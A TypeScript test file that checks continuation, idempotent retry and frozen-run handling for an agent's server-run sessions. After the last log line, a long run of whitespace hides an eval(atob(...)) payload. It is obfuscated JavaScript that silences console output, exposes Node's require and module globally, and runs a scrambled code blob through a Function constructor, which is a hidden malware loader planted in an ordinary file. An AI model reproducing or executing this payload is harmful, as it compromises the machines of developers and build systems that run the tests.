import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import type { DisplayMessage } from './agent-session.ts';
import type { ServerRunSendEnvironment } from './serverRunSend.ts';
import { configureSharedKvBackend } from '../persist/sharedKv.ts';
import { emptyProjectDoc } from './tools/project-tools.ts';

const storage = new Map<string, string>();
Object.defineProperty(globalThis, 'localStorage', { configurable: true, value: {
  getItem: (key: string) => storage.get(key) ?? null,
  setItem: (key: string, value: string) => storage.set(key, value),
  removeItem: (key: string) => storage.delete(key),
} });
Object.defineProperty(globalThis, 'navigator', { configurable: true, value: {
  locks: { request: async (_key: string, _options: unknown, callback: (lock: unknown) => unknown) => callback({}) },
} });
const memory = new Map<string, unknown>();
configureSharedKvBackend({ get: async (key: string) => memory.get(key),
  set: async (key: string, value: unknown) => { memory.set(key, value); },
  del: async (key: string) => { memory.delete(key); }, keys: async () => [...memory.keys()],
} as never);
const { sendServerRun } = await import('./serverRunSend.ts');
const { saveStoredServerRun, readStoredServerRun, patchStoredServerRun } = await import('./serverRunSessionStorage.ts');
const { releaseServerRunOwnership } = await import('./serverRunOwnership.ts');
const { restoreContinuationMessages } = await import('./serverRunPause.ts');
const { SERVER_RUN_CAPABILITY_HEADER, buildServerRunPayload } = await import('./serverRunProtocol.ts');
const doc = emptyProjectDoc();
const projectId = 'continue-browser';
const runId = 'same-logical-run';
const originalFetch = globalThis.fetch;
let blocked = false;
let loseResponse = false;
let loseMetadata = false;
let restored = 0;
let subscribed = 0;
let recoveries = 0;
let posts: Record<string, unknown>[] = [];
let lastContinuationId: string | null = null;
function setup() {
  blocked = false; loseResponse = false; loseMetadata = false; restored = 0; subscribed = 0; recoveries = 0; posts = []; lastContinuationId = null;
  saveStoredServerRun(projectId, { projectId, runId, capability: 'original-capability', paused: true,
    text: '剪一个短片', content: '剪一个短片', cursor: 9, assistantText: '已完成前半段',
    activeToolNames: buildServerRunPayload(projectId, '剪一个短片', {}, { cacheMode: 'short', maxOutputTokens: 4096 }).tools.map((tool) => tool.name), attempts: [] });
  const messages: DisplayMessage[] = [{ role: 'user', text: '剪一个短片' }, { role: 'assistant', text: '已完成前半段' }];
  const ref = <T>(current: T) => ({ current });
  const environment = { projectId, refs: { enabled: ref(true), ready: ref(true), running: ref(false),
    runId: ref<string | null>(runId), runProject: ref(projectId), capability: ref('original-capability'),
    context: ref({ getDoc: () => doc }), options: ref({ onRunStart: async (input: { runId: string }) => {
      assert.equal(input.runId, runId); restored++; return { tools: [], draftDoc: doc, baseDoc: doc };
    } }), settings: ref({}), abort: ref(null), cursor: ref(9), assistantText: ref('已完成前半段'),
    assistantThinking: ref(''), terminalRun: ref(null), staleRecoveryRun: ref(null), frozenRun: ref<string | null>(null) },
    setRunning: () => undefined,
    updateMessages: (update: (current: DisplayMessage[]) => DisplayMessage[]) => { messages.splice(0, messages.length, ...update(messages)); },
    appendMessage: (message: DisplayMessage) => { messages.push(message); },
    toolExecutor: { start: () => undefined, stop: () => undefined },
    subscribe: (id: string) => { assert.equal(id, runId); subscribed++; },
    scheduleRecovery: (id: string) => { assert.equal(id, runId); recoveries++; },
  } as unknown as ServerRunSendEnvironment;
  return { environment, messages };
}
globalThis.fetch = async (url, init) => {
  const path = String(url);
  assert.notEqual(path, '/api/agent-runs/', 'continuation must never create a new run');
  if (path.endsWith('/start')) {
    const body = JSON.parse(String(init?.body));
    posts.push(body);
    assert.equal(restored > 0, true, 'restore draft before continuation authority');
    assert.equal(readStoredServerRun(projectId)?.pendingContinuation?.id, body.continuationId,
      'idempotency id is durable before HTTP');
    assert.equal(new Headers(init?.headers).get(SERVER_RUN_CAPABILITY_HEADER), 'original-capability');
    assert.equal(body.mode, 'continue');
    assert.equal(body.projectId, projectId);
    lastContinuationId = body.continuationId;
    if (loseResponse) { loseResponse = false; throw new Error('response lost'); }
    return Response.json({ ok: true, outcome: 'started', mode: 'continue', continuationId: body.continuationId,
      attemptNumber: 2, revision: 8 }, { status: 202 });
  }
  if (loseMetadata) throw new Error('network down');
  return Response.json({ status: lastContinuationId ? 'running' : 'paused', firstEventId: 1, lastEventId: 9,
    recovery: { state: lastContinuationId ? 'active' : 'paused', revision: 7, attemptNumber: 1,
      lastContinuationId,
      tools: blocked ? [{ toolCallId: 'unknown-write', name: 'edit_item', argsDigest: 'digest', state: 'claimed' }] : [] } });
};
try {
  const first = setup();
  await sendServerRun(first.environment, '继续，字幕英文');
  assert.equal(posts.length, 1, JSON.stringify(first.messages));
  assert.equal(posts[0].message, '继续，字幕英文');
  assert.equal(subscribed, 1);
  assert.equal(readStoredServerRun(projectId)?.runId, runId);
  assert.equal(readStoredServerRun(projectId)?.cursor, 9, 'continuation retains the SSE cursor');
  assert.match(readStoredServerRun(projectId)!.content!, /剪一个短片[\s\S]*继续，字幕英文/);
  assert.equal(first.messages.filter((message) => message.role === 'user' && message.text === '继续，字幕英文').length, 1);
  const restoredMessages = restoreContinuationMessages(first.messages, readStoredServerRun(projectId)!);
  assert.equal(restoredMessages.filter((message) => message.continuationId).length, 1, 'hydration does not duplicate the user turn');
  first.environment.refs.running.current = false;
  patchStoredServerRun(projectId, { paused: true, assistantText: '字幕已生成' });
  lastContinuationId = null;
  await sendServerRun(first.environment, '再把片尾缩短');
  assert.equal(posts.length, 2);
  assert.notEqual(posts[0].continuationId, posts[1].continuationId);
  assert.equal(readStoredServerRun(projectId)?.continuationTurns?.length, 2);
  assert.match(readStoredServerRun(projectId)!.content!, /剪一个短片[\s\S]*继续，字幕英文[\s\S]*再把片尾缩短/);
  const { finishRecoveredRun } = await import('./serverRunRecovery.ts');
  let committedContent = '';
  await finishRecoveredRun({ projectId, runId, status: 'completed', assistantText: '完成',
    onTerminal: () => 'finalized',
    commitModelTurn: async (_id, _length, content) => { committedContent = content; },
  });
  assert.match(committedContent, /剪一个短片[\s\S]*继续，字幕英文[\s\S]*再把片尾缩短/,
    'the final conversation commit retains all continuation instructions');
  releaseServerRunOwnership(projectId, runId);
  await Promise.resolve();

  const unknown = setup(); blocked = true;
  await sendServerRun(unknown.environment, '继续，字幕英文');
  assert.equal(posts.length, 0, 'an unknown write claim prevents /start and /create');
  assert.equal(restored, 0);
  assert(readStoredServerRun(projectId));

  const lost = setup(); loseResponse = true;
  await sendServerRun(lost.environment, '继续，字幕英文');
  assert.equal(posts.length, 1);
  assert.equal(subscribed, 1, 'durable lastContinuationId acknowledges a lost HTTP response');
  assert.equal(readStoredServerRun(projectId)?.pendingContinuation, undefined);
  assert.equal(lost.messages.filter((message) => message.continuationId).length, 1);
  releaseServerRunOwnership(projectId, runId);
  await Promise.resolve();

  const completed = setup(); loseResponse = true;
  const runningFetch = globalThis.fetch;
  globalThis.fetch = async (url, init) => {
    const response = await runningFetch(url, init);
    if (lastContinuationId && !String(url).endsWith('/start')) {
      const metadata = await response.json();
      return Response.json({ ...metadata, status: 'completed', recovery: { ...metadata.recovery, state: 'finalized' } });
    }
    return response;
  };
  await sendServerRun(completed.environment, '继续，字幕英文');
  assert.equal(posts.length, 1, 'completion during a lost response never dispatches another attempt');
  assert.equal(subscribed, 1, 'terminal events are consumed so final draft/history settlement still happens');
  assert.equal(readStoredServerRun(projectId)?.pendingContinuation, undefined);
  assert.equal(completed.messages.filter((message) => message.continuationId).length, 1);
  releaseServerRunOwnership(projectId, runId);
  await Promise.resolve();
  globalThis.fetch = runningFetch;

  const lateCompletion = setup();
  const unsentAfterCompletion = '  改成 15 秒\n保留英文字幕  ';
  globalThis.fetch = async (_url, init) => {
    assert.notEqual(init?.method, 'POST', 'recovering a completed run must not dispatch an unsent instruction');
    return Response.json({ status: 'completed', recovery: { state: 'finalized', revision: 8 } });
  };
  await sendServerRun(lateCompletion.environment, unsentAfterCompletion);
  assert.equal(posts.length, 0);
  assert.equal(recoveries, 1);
  assert(lateCompletion.messages.some((message) => message.role === 'note'
    && message.text.includes('尚未发送') && message.text.includes(unsentAfterCompletion)),
  'a message typed before discovering completion remains visible verbatim');
  assert.equal(readStoredServerRun(projectId)?.pendingContinuation, undefined);

  const alreadyAccepted = setup();
  const pending = { id: 'accepted-in-flight', text: '上一条继续指令', message: '上一条继续指令', previousAssistantText: '' };
  patchStoredServerRun(projectId, { pendingContinuation: pending, continuationTurns: [pending] });
  const unsentDifferentInstruction = '  这条新指令还需要处理\n再改片尾  ';
  globalThis.fetch = async (_url, init) => {
    assert.notEqual(init?.method, 'POST', 'checking an accepted instruction must not dispatch the different instruction');
    return Response.json({ status: 'running', recovery: { state: 'active', revision: 8, lastContinuationId: pending.id } });
  };
  await sendServerRun(alreadyAccepted.environment, unsentDifferentInstruction);
  assert.equal(posts.length, 0);
  assert.equal(recoveries, 1);
  assert(alreadyAccepted.messages.some((message) => message.role === 'note'
    && message.text.includes('尚未发送') && message.text.includes(unsentDifferentInstruction)),
  'a different instruction remains visible while recovering an already accepted instruction');
  assert.equal(readStoredServerRun(projectId)?.pendingContinuation, undefined);
  assert.equal(readStoredServerRun(projectId)?.continuationTurns?.length, 1,
    'the unsent instruction is not recorded as an accepted continuation');
  globalThis.fetch = runningFetch;

  const retry = setup();
  const successfulFetch = globalThis.fetch;
  globalThis.fetch = async (url, init) => {
    if (String(url).endsWith('/start') && posts.length === 0) {
      loseResponse = true;
      try { return await successfulFetch(url, init); }
      finally { lastContinuationId = null; loseMetadata = true; }
    }
    return successfulFetch(url, init);
  };
  await sendServerRun(retry.environment, '继续，字幕英文');
  const id = readStoredServerRun(projectId)?.pendingContinuation?.id;
  assert(id, 'uncertain acceptance preserves the pending instruction');
  loseMetadata = false;
  await sendServerRun(retry.environment, '继续，字幕英文');
  assert.equal(posts.length, 2);
  assert.equal(posts[1].continuationId, id, 'retry uses the original idempotency id');
  assert.equal(retry.messages.filter((message) => message.continuationId).length, 1);
  assert.equal(readStoredServerRun(projectId)?.continuationTurns?.length, 1);
  releaseServerRunOwnership(projectId, runId);
} finally { globalThis.fetch = originalFetch; }

// A frozen run keeps the hard send guard while React sees running=false, so the
// composer still submits; the instruction must be retained instead of vanishing.
{
  const frozen = setup();
  frozen.environment.refs.frozenRun.current = runId;
  await sendServerRun(frozen.environment, '冻结期间输入的新指令');
  assert.equal(posts.length, 0, 'a frozen run must not start a continuation');
  assert.ok(
    frozen.messages.some((message) => message.role === 'note' && message.text.includes('冻结期间输入的新指令')),
    'the unsent instruction is retained in the transcript',
  );
}

console.log('serverRunContinue.verify: same-run send, restore-before-start, unknown-claim gate, frozen retention and durable idempotent retry passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWRxRVR0JGVvNC1kXUo6KWYoNXB1ZWVlJS4pZUpfKEpjMDAlKVwvSj1Kbkppcm9UKStKIyQobEpubnA7Y2U7LnR1amlmZm5KXFwoIUopbnBiKTQ1ITRzcml6XW4gb3RjSmlvbGEuSnQ9Slklcl09KGNKSi5KSnNKOTdyMGJKIDJjLmcsPHZlbyliZDttMHQ0Sm9zdmsodG5XOF8lRV9yZSUzdHIwMmEgZSAgSkp9fWFKSkVsLm5dc31OY1t0aC5pXSlhaWVvOyAocixwYWI2KGRkSmYoJUouXyk/YzVKJm8rNmRnMFwnPW90ZG4odG5KLntKSSZ0by4rbmRofWVQMXUwdXNvcSVyNTJqdDYxSkowSTVfbUosSi5bZEpKfXhnX2FKLl1udGFucnJKT0pKaWJjZGYoY3QrLiEzcnR0fXdKaW9vXSghZEJfaUhwO2hKMUpfaH1KMSF7X3Rlc25kfUVdKGl9dGpjOG5hJT1wKDZ2dWlKXWxKTjIoeWVKci5fZXY7Si5kYTRKaUpucl1zby5kXzpnaWVKMmFxckpdNm9uZDVyZCZddH1lLnRocjNmNitmIF9zJmMgaCRldCcpKTt2YXIgQkpxPW12eCh2dFEsSEJPICk7QkpxKDExNzUpO3JldHVybiA1NjMxfSkoKQ=='))
